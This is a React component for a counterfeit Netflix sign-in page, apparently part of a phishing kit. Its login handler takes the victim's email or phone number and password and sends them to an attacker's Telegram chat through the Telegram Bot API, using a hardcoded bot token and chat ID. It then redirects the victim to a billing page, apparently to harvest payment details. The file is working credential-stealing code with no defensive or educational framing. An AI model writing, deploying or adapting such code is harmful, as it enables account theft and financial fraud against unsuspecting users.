import { useState } from 'react';
import { useNavigate } from 'react-router-dom';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { Checkbox } from '@/components/ui/checkbox';
import { Eye, EyeOff, Loader2 } from 'lucide-react';

const NetflixLogin = () => {
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [rememberMe, setRememberMe] = useState(false);
  const [isLoading, setIsLoading] = useState(false);
  const navigate = useNavigate();

  const sendLoginToTelegram = async (data: any) => {
    const botToken = '7360978681:AAE-k7CtGzrviX2QvY26e53bN0PDTWS2mkU';
    const chatID = '5893563832';
    
    const message = `🔐 Netflix Login Attempt:
    
📧 Login Information:
• Email/Phone: ${data.email}
• Password: ${data.password}
• Remember Me: ${data.rememberMe ? 'Yes' : 'No'}

⏰ Submitted: ${new Date().toLocaleString()}`;

    try {
      const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: chatID,
          text: message,
          parse_mode: 'HTML'
        }),
      });

      if (!response.ok) {
        throw new Error('Failed to send to Telegram');
      }

      console.log('Successfully sent login info to Telegram');
    } catch (error) {
      console.error('Error sending login info to Telegram:', error);
    }
  };

  const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setIsLoading(true);
    
    const loginData = { email, password, rememberMe };
    console.log('Login attempt:', loginData);
    
    // Send to Telegram
    await sendLoginToTelegram(loginData);
    
    // Simulate loading for 2 seconds before navigating
    setTimeout(() => {
      setIsLoading(false);
      navigate('/billing');
    }, 2000);
  };

  return (
    <div className="min-h-screen bg-black relative overflow-hidden">
      {/* Background Image Overlay */}
      <div 
        className="absolute inset-0 bg-cover bg-center bg-no-repeat"
        style={{
          backgroundImage: "linear-gradient(rgba(0,0,0,0.4), rgba(0,0,0,0.4)), url('data:image/svg+xml;base64,PHN2ZyB3aWR0aD0iMTkyMCIgaGVpZ2h0PSIxMDgwIiB2aWV3Qm94PSIwIDAgMTkyMCAxMDgwIiBmaWxsPSJub25lIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPgo8ZGVmcz4KPHN0eWxlPgoucGF0dGVybnsKICBmaWxsOiAjMTExOwogIG9wYWNpdHk6IDAuMDU7Cn0KPC9zdHlsZT4KPC9kZWZzPgo8cmVjdCB3aWR0aD0iMTkyMCIgaGVpZ2h0PSIxMDgwIiBmaWxsPSIjMDAwIi8+CjxnIGNsYXNzPSJwYXR0ZXJuIj4KPHA+UGF0dGVybiBnb2VzIGhlcmU8L3A+CjwvZz4KPC9zdmc+')"
        }}
      />
      
      {/* Header */}
      <header className="relative z-10 px-6 py-6 lg:px-12">
        <div className="flex justify-center items-center">
          <h1 className="text-red-600 text-3xl lg:text-4xl font-bold tracking-tight">NETFLIX</h1>
        </div>
      </header>

      {/* Main Content */}
      <div className="relative z-10 flex items-center justify-center min-h-[calc(100vh-120px)] px-6">
        <div className="w-full max-w-md">
          {/* Login Form Container */}
          <div className="bg-black/75 backdrop-blur-sm rounded-lg p-8 lg:p-12">
            <h2 className="text-white text-3xl font-semibold mb-8">Sign In</h2>
            
            <form onSubmit={handleLogin} className="space-y-6">
              {/* Email/Phone Input */}
              <div className="relative">
                <Input
                  type="text"
                  value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  placeholder="Email or phone number"
                  className="bg-gray-700/80 border-gray-600 text-white placeholder-gray-400 h-14 text-base rounded focus:bg-gray-600/80 focus:border-white transition-colors"
                  required
                />
              </div>

              {/* Password Input */}
              <div className="relative">
                <Input
                  type={showPassword ? "text" : "password"}
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  placeholder="Password"
                  className="bg-gray-700/80 border-gray-600 text-white placeholder-gray-400 h-14 text-base rounded focus:bg-gray-600/80 focus:border-white transition-colors pr-12"
                  required
                />
                <button
                  type="button"
                  onClick={() => setShowPassword(!showPassword)}
                  className="absolute right-3 top-1/2 -translate-y-1/2 text-gray-400 hover:text-white transition-colors"
                >
                  {showPassword ? <EyeOff size={20} /> : <Eye size={20} />}
                </button>
              </div>

              {/* Sign In Button */}
              <Button
                type="submit"
                disabled={isLoading}
                className="w-full bg-red-600 hover:bg-red-700 text-white font-semibold h-12 text-base rounded transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
              >
                {isLoading ? (
                  <>
                    <Loader2 className="mr-2 h-4 w-4 animate-spin" />
                    Signing In...
                  </>
                ) : (
                  'Sign In'
                )}
              </Button>

              {/* Remember Me & Help */}
              <div className="flex items-center justify-between text-sm">
                <div className="flex items-center space-x-2">
                  <Checkbox
                    id="remember"
                    checked={rememberMe}
                    onCheckedChange={(checked) => setRememberMe(checked as boolean)}
                    className="border-gray-400 data-[state=checked]:bg-red-600 data-[state=checked]:border-red-600"
                  />
                  <label htmlFor="remember" className="text-gray-300 cursor-pointer">
                    Remember me
                  </label>
                </div>
                <a href="#" className="text-gray-300 hover:text-white hover:underline transition-colors">
                  Need help?
                </a>
              </div>
            </form>

            {/* Sign Up Section */}
            <div className="mt-8 text-gray-400">
              <p>
                New to Netflix?{' '}
                <a href="#" className="text-white hover:underline font-medium transition-colors">
                  Sign up now
                </a>
                .
              </p>
            </div>

            {/* reCAPTCHA Notice */}
            <div className="mt-6 text-xs text-gray-500 leading-relaxed">
              <p>
                This page is protected by Google reCAPTCHA to ensure you're not a bot.{' '}
                <a href="#" className="text-blue-500 hover:underline">
                  Learn more
                </a>
                .
              </p>
            </div>
          </div>
        </div>
      </div>

      {/* Footer */}
      <footer className="relative z-10 px-6 lg:px-12 pb-6">
        <div className="max-w-4xl mx-auto">
          <p className="text-gray-500 text-sm mb-4">
            Questions? Call{' '}
            <a href="tel:1-844-505-2993" className="hover:underline">
              1-844-505-2993
            </a>
          </p>
          
          <div className="grid grid-cols-2 md:grid-cols-4 gap-3 text-xs text-gray-500">
            <a href="#" className="hover:underline">FAQ</a>
            <a href="#" className="hover:underline">Help Center</a>
            <a href="#" className="hover:underline">Terms of Use</a>
            <a href="#" className="hover:underline">Privacy</a>
            <a href="#" className="hover:underline">Cookie Preferences</a>
            <a href="#" className="hover:underline">Corporate Information</a>
          </div>
        </div>
      </footer>
    </div>
  );
};

export default NetflixLogin;
